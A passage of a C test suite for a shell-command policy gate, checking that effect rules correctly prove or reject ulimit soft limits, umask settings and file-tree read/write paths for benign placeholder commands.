        "ulimit -S -t 7 && { ( builtin ulimit -S -t 12 <config ); worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -t 7 && ( ulimit -Ht; worker )", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "( ulimit -S -t 12 && { ulimit -St <config || worker; } )",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4847);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4847);
  const char *covered[] = {
      "ulimit -S -t 7 && worker",
      "ulimit -t 7 && worker",
      "! ulimit -S -t 7 || worker",
      "ulimit -S -t 7 <config && worker",
      "command ulimit -S -t 7 && worker",
      "builtin ulimit -S -t 7 && worker",
      "ulimit -S -t 7 && { ulimit -S -t; worker; }",
      "if probe; then ulimit -S -t 4; else ulimit -S -t 7; fi && worker",
      "ulimit -S -t 12 && ulimit -S -t 7 && worker",
      "ulimit -S -t 7 && { ulimit -S -t 12 || worker; }",
  };
  for (size_t j = 0; j < sizeof covered / sizeof *covered; ++j) {
    check(gate, covered[j], SG_EFFECT_NO_MATCH, 0, 0);
    CHECK(shell_dep_graph_validate(&graph).valid);
  }

  const char *unproved[] = {
      "worker",
      "ulimit -S -t 7; worker",
      "ulimit -S -t 7 || worker",
      "ulimit -S -t 7 <config || worker",
      "! ulimit -S -t 7 && worker",
      "(ulimit -S -t 7); worker",
      "ulimit -S -t 7 | :; worker",
      "ulimit -S -t 7 && { ulimit -S -t unlimited; worker; }",
      "if probe; then ulimit -S -t 4; else ulimit -S -t 8; fi && worker",
      "ulimit -S -t 429496729600 && worker",
  };
  for (size_t j = 0; j < sizeof unproved / sizeof *unproved; ++j)
    check(gate, unproved[j], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4847);
  check(gate, "ulimit -S -t 12 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4847);
  check(gate,
        "if probe; then ulimit -S -t 8; else ulimit -S -t 12; fi && worker",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4847);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4847);
  check(gate, "probe", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t limits[] = {rule, rule};
  limits[0].id = 4848;
  limits[0].first.maximum_cpu_seconds = 12;
  limits[0].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, limits, 2) == SG_OK);
  check(gate, "ulimit -S -t 8 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4847);
  check(gate, "ulimit -S -t 13 && worker", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 4848);

  sg_effect_rule_t invalid = rule;
  invalid.first.maximum_cpu_seconds = UINT32_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_inherited_descriptor_soft_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("ulimit * * *");
  add_command_pattern(commands, "ulimit * *");
  add_command_pattern(commands, "ulimit *");
  add_command_pattern(commands, "command ulimit * * *");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rules[] = {
      {.id = 4874,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_NOFILE_SOFT_LIMIT,
                 .maximum_open_descriptors = 64,
                 .owner_policy = worker}},
      {.id = 4875,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_CPU_SOFT_LIMIT,
                 .maximum_cpu_seconds = 7,
                 .owner_policy = worker}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  check(gate, "( command ulimit -S -n 64 <config && worker )",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 64 && worker", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check(gate, "ulimit -n 64 && worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command ulimit -S -n 64 && worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! ulimit -S -n 64 || worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 64 && { ulimit -H -t; worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then ulimit -S -n 48; else ulimit -S -n 64; fi && worker",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 64 && { ulimit -S -n 128 <fixture || worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 128 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4874);
  check(gate,
        "if probe; then ulimit -S -n 64; else ulimit -S -n 128; fi && worker",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4874);
  check(gate, "ulimit -S -n 64; worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4874);
  check(gate, "(ulimit -S -n 64); worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4874);
  check(gate, "ulimit -S -n 64 | :; worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4874);
  check(gate, "ulimit -S -n 64 && { ulimit -S -n unlimited; worker; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4874);

  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "ulimit -S -n 64 && ulimit -S -t 7 && worker", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "ulimit -S -t 7 && ulimit -S -n 64 && worker", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "ulimit -S -n 64 && ulimit -S -t 9 && worker", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4875);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4875);
  check(gate, "ulimit -S -t 7 && worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4874);
  check(gate, "ulimit -S -n 64 && worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4875);
  sg_effect_rule_t invalid = rules[0];
  invalid.first.maximum_open_descriptors = UINT32_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  sg_effect_rule_t interval = rules[0];
  interval.first.minimum_soft_limit = 48;
  CHECK(sg_gate_set_effect_rules(gate, &interval, 1) == SG_OK);
  check(gate, "ulimit -S -n 47 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4874);
  check(gate, "ulimit -S -n 48 && worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 64 && worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -n 65 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4874);
  check(gate,
        "if probe; then ulimit -S -n 48; else ulimit -S -n 64; fi && worker",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then ulimit -S -n 36; else ulimit -S -n 40; fi && worker",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4874);
  check(gate,
        "if probe; then ulimit -S -n 36; else ulimit -S -n 80; fi && worker",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4874);
  interval.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &interval, 1) == SG_OK);
  check(gate, "ulimit -S -n 47 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4874);
  check(gate, "ulimit -S -n 48; worker", SG_EFFECT_NO_MATCH, 0, 0);
  interval.first.minimum_soft_limit = 65;
  CHECK(sg_gate_set_effect_rules(gate, &interval, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_inherited_process_soft_limit(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("ulimit * * *");
  add_command_pattern(commands, "ulimit * *");
  add_command_pattern(commands, "ulimit *");
  add_command_pattern(commands, "command ulimit * * *");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t limits[] = {
      {.id = 4882,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_NPROC_SOFT_LIMIT,
                 .maximum_processes = 512,
                 .owner_policy = worker}},
      {.id = 4883,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_NOFILE_SOFT_LIMIT,
                 .maximum_open_descriptors = 64,
                 .owner_policy = worker}},
      {.id = 4884,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_CPU_SOFT_LIMIT,
                 .maximum_cpu_seconds = 7,
                 .owner_policy = worker}},
  };
  CHECK(sg_gate_set_effect_rules(gate, limits, 1) == SG_OK);
  const char *covered[] = {
      "ulimit -S -u 512 && worker",
      "ulimit -u 512 && worker",
      "command ulimit -S -u 512 && worker",
      "! ulimit -S -u 512 || worker",
      "ulimit -S -u 512 && { ulimit -H -u; worker; }",
      "ulimit -S -u 512 && { ulimit -S -u 1024 <fixture || worker; }",
      "if probe; then ulimit -S -u 256; else ulimit -S -u 512; fi && worker",
  };
  for (size_t j = 0; j < sizeof covered / sizeof *covered; ++j) {
    check(gate, covered[j], SG_EFFECT_NO_MATCH, 0, 0);
    CHECK(shell_dep_graph_validate(&graph).valid);
  }
  static const char *unproved[] = {
      "worker",
      "ulimit -S -u 512; worker",
      "ulimit -S -u 512 <fixture || worker",
      "(ulimit -S -u 512); worker",
      "ulimit -S -u 512 | :; worker",
      "ulimit -S -u 512 && { ulimit -H -u 1024; worker; }",
      "ulimit -S -u 512 && { ulimit -S -u unlimited; worker; }",
      "if probe; then ulimit -S -u 512; else ulimit -S -u 1024; fi && worker",
  };
  for (size_t j = 0; j < sizeof unproved / sizeof *unproved; ++j)
    check(gate, unproved[j], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4882);
  check(gate, "ulimit -S -u 1024 && worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4882);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4882);

  /* A symbolic update is uncertain only for its own resource. A
   * potentially multi-operation invocation still invalidates all. */
  CHECK(sg_gate_set_effect_rules(gate, limits, 1) == SG_OK);
  check(gate, "ulimit -S -u 512 && { ulimit -S -n hard; worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -u 512 && { ulimit -S -t unlimited || worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -u 512 && { ulimit -S -n 40 -u 513; worker; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4882);

  CHECK(sg_gate_set_effect_rules(gate, limits, 3) == SG_OK);
  static const char *setters[] = {"ulimit -S -u 512", "ulimit -S -n 64",
                                  "ulimit -S -t 7"};
  for (unsigned first = 0; first < 3; ++first) {
    for (unsigned second = 0; second < 3; ++second) {
      if (first == second)
        continue;
      char source[128];
      int len = snprintf(source, sizeof source, "%s && %s && %s && worker",
                         setters[first], setters[second],
                         setters[3u - first - second]);
      CHECK(len > 0 && (size_t)len < sizeof source);
      check(gate, source, SG_EFFECT_NO_MATCH, 0, 0);
    }
  }
  check(gate, "ulimit -S -n 64 && ulimit -S -t 7 && worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4882);
  check(gate, "ulimit -S -u 512 && ulimit -S -t 7 && worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4883);
  check(gate, "ulimit -S -u 512 && ulimit -S -n 64 && worker",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4884);
  check(gate,
        "ulimit -S -u 512 && ulimit -S -n 128 && ulimit -S -t 7 && worker",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4883);
  sg_effect_rule_t invalid = limits[0];
  invalid.first.maximum_processes = UINT32_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

/* Drive each resource through the installed command rule and the shared
 * scheduling, validation and raw-return paths, without changing OS limits. */
static void check_inherited_size_limit(sg_effect_kind_t kind, uint32_t bound,
                                       uint64_t id, const char *flag) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("ulimit * * *");
  add_command_pattern(commands, "ulimit * *");
  add_command_pattern(commands, "command ulimit * * *");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, ":");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rule = {
      .id = id,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = kind,
                .maximum_soft_limit = bound,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const struct {
    const char *format;
    sg_effect_status_t status;
  } cases[] = {
      {"ulimit -S %s %u && worker", SG_EFFECT_NO_MATCH},
      {"command ulimit -S %s %u && worker", SG_EFFECT_NO_MATCH},
      {"! ulimit -S %s %u || worker", SG_EFFECT_NO_MATCH},
      {"ulimit -S %s %u <config || worker", SG_EFFECT_UNKNOWN},
      {"(ulimit -S %s %u); worker", SG_EFFECT_UNKNOWN},
      {"ulimit -S %s %u | :; worker", SG_EFFECT_UNKNOWN},
  };
  char script[192];
  for (size_t i = 0; i < sizeof(cases) / sizeof(*cases); ++i) {
    int length = snprintf(script, sizeof script, cases[i].format, flag, bound);
    CHECK(length > 0 && (size_t)length < sizeof script);
    bool pass = cases[i].status == SG_EFFECT_NO_MATCH;
    check(gate, script, cases[i].status, pass ? 0 : SG_VERDICT_DENY,
          pass ? 0 : id);
    CHECK(shell_dep_graph_validate(&graph).valid);
  }
  int length = snprintf(script, sizeof script, "ulimit -S %s %u && worker",
                        flag, bound + 1u);
  CHECK(length > 0 && (size_t)length < sizeof script);
  check(gate, script, SG_EFFECT_MATCH, SG_VERDICT_DENY, id);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == id);
  length = snprintf(
      script, sizeof script,
      "if probe; then ulimit -S %s %u; else ulimit -S %s %u; fi && worker",
      flag, bound, flag, bound + 1u);
  CHECK(length > 0 && (size_t)length < sizeof script);
  check(gate, script, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, id);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_inherited_as_soft_limit(void) {
  check_inherited_size_limit(SG_EFFECT_COMMAND_AS_SOFT_LIMIT, 4096, 60000,
                             "-v");
}

static void test_inherited_stack_soft_limit(void) {
  check_inherited_size_limit(SG_EFFECT_COMMAND_STACK_SOFT_LIMIT, 2048, 60001,
                             "-s");
}

static void test_inherited_data_soft_limit(void) {
  check_inherited_size_limit(SG_EFFECT_COMMAND_DATA_SOFT_LIMIT, 8192, 60002,
                             "-d");
}

static void test_inherited_core_soft_limit(void) {
  check_inherited_size_limit(SG_EFFECT_COMMAND_CORE_SOFT_LIMIT, 32, 60003,
                             "-c");
}

static void test_inherited_fsize_soft_limit(void) {
  check_inherited_size_limit(SG_EFFECT_COMMAND_FSIZE_SOFT_LIMIT, 256, 60004,
                             "-f");
}

static void test_distinct_size_limit_seeds(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("ulimit * * *");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *worker = command_policy("worker");
  const sg_effect_rule_t limits[] = {
      {.id = 60005,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_FSIZE_SOFT_LIMIT,
                 .maximum_file_size_kib = 0,
                 .owner_policy = worker}},
      {.id = 60006,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_CORE_SOFT_LIMIT,
                 .maximum_core_file_kib = 0,
                 .owner_policy = worker}},
  };
  CHECK(sg_gate_set_effect_rules(gate, limits, 2) == SG_OK);
  check(gate, "worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60005);
  check(gate, "ulimit -S -c 0 && worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        60005);
  check(gate, "ulimit -S -f 0 && worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        60006);
  check(gate, "ulimit -S -f 0 && ulimit -S -c 0 && worker", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "ulimit -S -c 0 && ulimit -S -f 0 && worker", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate,
        "ulimit -S -f 0 && ulimit -S -c 0 && { ulimit -S -f 1bad || worker; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "ulimit -S -c 0 && { false && ulimit -S -f 0; worker; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60005);
  check(gate,
        "ulimit -S -f 0 && ulimit -S -c 0 && { ulimit -S -f 429496729600; "
        "worker; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60005);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_proved_launch_umask(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *commands = command_policy("umask *");
  add_command_pattern(commands, "create");
  add_command_pattern(commands, "create *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *creator = command_policy("create");
  sg_effect_rule_t rule = {
      .id = 4794,
      .first = {.kind = SG_EFFECT_COMMAND_UMASK,
                .required_umask = 0077,
                .owner_policy = creator},
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check(gate, "umask 022; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4794);
  CHECK(hit.first_edge == UINT32_MAX);
  CHECK(graph.nodes[hit.first_owner].cmd.token_lens[0] == 6);
  CHECK(!memcmp(graph.nodes[hit.first_owner].cmd.tokens[0], "create", 6));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4794);

  check(gate, "if probe; then umask 022; else umask 000; fi; create",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4794);
  check(gate, "if probe; then umask 022; else umask 077; fi; create",
        SG_EFFECT_NO_MATCH, 0, 0);
  /* Both arms omit something, but no particular required bit is known
   * clear on both arms. This action uses individual shared bit proofs. */
  check(gate, "if probe; then umask 037; else umask 040; fi; create",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then umask 022; create; else umask 077; create; fi",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4794);
  check(gate, "probe && umask 022; create", SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "umask go=r; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4794);
  check(gate, "umask go=; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask g=o; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 000; umask g=o; create", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4794);
  check(gate, "umask 000; umask \"$mode\"; create", SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "umask 022 <config && create", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4794);
  check(gate, "umask 022 <config || create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 000; umask 077 <config || create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4794);
  check(gate, "umask 077; umask 022 <config || create", SG_EFFECT_NO_MATCH, 0,
        0);

  check(gate, "false && create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 000; exit 0; create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "(umask 000); create", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 000 | create", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check(gate, "umask 022; false | [[ a == a ]] && create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4794);
  check(gate, "umask 022; true | [[ a != a ]] && create", SG_EFFECT_NO_MATCH, 0,
        0);

  check(gate, "umask 000; probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 000; create public", SG_EFFECT_NO_MATCH, 0, 0);
  st_policy_t *private_creator = command_policy("create private");
  rule.first.owner_policy = private_creator;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "umask 022; create private", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4794);
  check(gate, "umask 022; create \"$classification\"", SG_EFFECT_NO_MATCH, 0,
        0);
  rule.first.owner_policy = creator;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(private_creator);

  sg_effect_rule_t strict = rule;
  strict.id = 4797;
  strict.action = SG_EFFECT_REQUIRE;
  strict.outcome = SG_VERDICT_REVIEW;
  sg_effect_rule_t together[] = {rule, strict};
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check(gate, "create", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 4797);
  check(gate, "umask 022; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4794);
  check(gate, "umask 077; create", SG_EFFECT_NO_MATCH, 0, 0);
  /* At equal severity a later proof replaces an earlier unknown. */
  together[0].id = 4798;
  together[1].first.required_umask = 0100;
  together[1].outcome = SG_VERDICT_DENY;
  CHECK(sg_gate_set_effect_rules(gate, together, 2) == SG_OK);
  check(gate, "umask go=r; create", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4798);
  check(gate, "umask go=; create", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4797);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  for (unsigned left = 0; left < 8; ++left) {
    for (unsigned right = 0; right < 8; ++right) {
      const unsigned need = 07u;
      char script[96];
      int len =
          snprintf(script, sizeof script,
                   "if probe; then umask %03o; else umask %03o; fi; create",
                   left, right);
      CHECK(len > 0 && (size_t)len < sizeof script);
      sg_effect_rule_t sampled = rule;
      sampled.first.required_umask = need;
      const bool clear = (need & ~(left | right)) != 0;
      const bool sufficient = (need & left & right) == need;
      CHECK(sg_gate_set_effect_rules(gate, &sampled, 1) == SG_OK);
      check(gate, script, clear ? SG_EFFECT_MATCH : SG_EFFECT_NO_MATCH,
            clear ? SG_VERDICT_DENY : 0, clear ? 4794 : 0);
      sampled.action = SG_EFFECT_REQUIRE;
      CHECK(sg_gate_set_effect_rules(gate, &sampled, 1) == SG_OK);
      sg_effect_status_t expected = clear        ? SG_EFFECT_MATCH
                                    : sufficient ? SG_EFFECT_NO_MATCH
                                                 : SG_EFFECT_UNKNOWN;
      check(gate, script, expected, sufficient ? 0 : SG_VERDICT_DENY,
            sufficient ? 0 : 4794);
    }
  }
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  /* Neither branch of an inspection changes the launch mask. */
  rule.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "umask 077; shopt -p -o >receipt; create", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "umask 022; shopt -p -o >receipt; create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4794);
  check(gate, "umask 077; ( set +o >receipt; create ); create",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "umask 022; ( set +o >receipt; create ); create", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4794);
  sg_gate_free(gate);
  st_policy_free(creator);
  st_policy_free(commands);
}

static void test_retained_file_tree_effects(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit *");
  add_command_pattern(commands, "inspect *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "cd *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4799,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_FILE_READ,
                .path = "/project/tree",
                .path_length = sizeof("/project/tree") - 1u,
                .file_path_match = SG_EFFECT_PATH_IN_TREE},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "inspect row <tree", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  sg_effect_result_t hit = check(gate, "inspect row <./tree//nested/item",
                                 SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  CHECK(graph.edges[hit.first_edge].type == SHELL_EDGE_READ);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4799);
  check(gate, "inspect row <trees/item", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "inspect row >tree/item", SG_EFFECT_NO_MATCH, 0, 0);

  rule.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "inspect row <trees/item", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4799);
  check(gate, "inspect row <tree/item", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "inspect row <tree/a/../item", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "inspect row <\"$source\"", SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_RESTRICT_ON_MATCH;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "inspect row <tree/a/../item", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 4799);
  check(gate, "inspect row <\"$source\"", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        4799);
  rule.action = SG_EFFECT_DENY_IF;
  rule.first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t output = rule;
  output.first.kind = SG_EFFECT_FILE_OUTPUT;
  CHECK(sg_gate_set_effect_rules(gate, &output, 1) == SG_OK);
  check(gate, "emit row >tree/item", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  check(gate, "emit row >>tree/log", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  check(gate, "emit row >trees/item", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "emit row <tree/item", SG_EFFECT_NO_MATCH, 0, 0);
  output.first.kind = SG_EFFECT_FILE_OUTPUT_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &output, 1) == SG_OK);
  check(gate, "emit row >tree/item", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  check(gate, "emit row >>tree/log", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t joined = rule;
  joined.second = rule.first;
  joined.second.kind = SG_EFFECT_FILE_OUTPUT;
  joined.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &joined, 1) == SG_OK);
  check(gate, "emit row <tree/input >tree/output", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t pair = check(gate, "emit row <tree/item >./tree/item",
                                  SG_EFFECT_MATCH, SG_VERDICT_DENY, 4799);
  CHECK(pair.first_edge != pair.second_edge);
